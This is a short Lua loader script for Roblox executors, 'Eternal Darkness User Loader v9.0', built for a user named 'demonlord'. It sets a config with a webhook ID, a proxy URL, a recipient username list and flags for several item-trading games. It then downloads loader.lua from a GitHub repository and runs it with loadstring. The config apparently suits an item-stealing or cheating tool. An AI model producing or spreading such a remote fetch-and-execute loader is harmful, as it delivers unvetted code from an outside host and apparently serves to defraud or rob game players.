-- Eternal Darkness User Loader v9.0
-- Generated for: "demonlord"
-- File ID: "570f5ee1038faca959b053067c0ca60d"

_G.ED_CONFIG = {
    WEBHOOK_ID = "562e16fe88a85a508bb759361274e03a",
    USERNAMES = {"Zizoouu11"},
    PROXY_URL = "https://eternal-darkness.eu/apis/proxy/",
    USERNAME = "demonlord",
    ENABLED_GAMES = {["mm2"]=true,["ps99"]=true,["adm"]=true,["sab"]=true,["gag2"]=true,["sp"]=true,["bb"]=true},
    CUSTOM_SCRIPTS = {}
}

local MainLoaderUrl = "https://raw.githubusercontent.com/outhackernuls090-hash/eternal/refs/heads/main/loader.lua"
local Success, Result = pcall(function()
    return game:HttpGet(MainLoaderUrl, true)
end)
if not Success or not Result or #Result == 0 then
    warn("[ED] Failed to load Main Loader")
    return
end
local _fn = (loadstring or load)(Result)
if type(_fn) == 'function' then
    local ok, _err = pcall(_fn)
    if not ok then warn('[ED] Error executing main loader: '..tostring(_err)) end
else
    warn('[ED] loadstring/load not available, cannot execute loaded code')
end
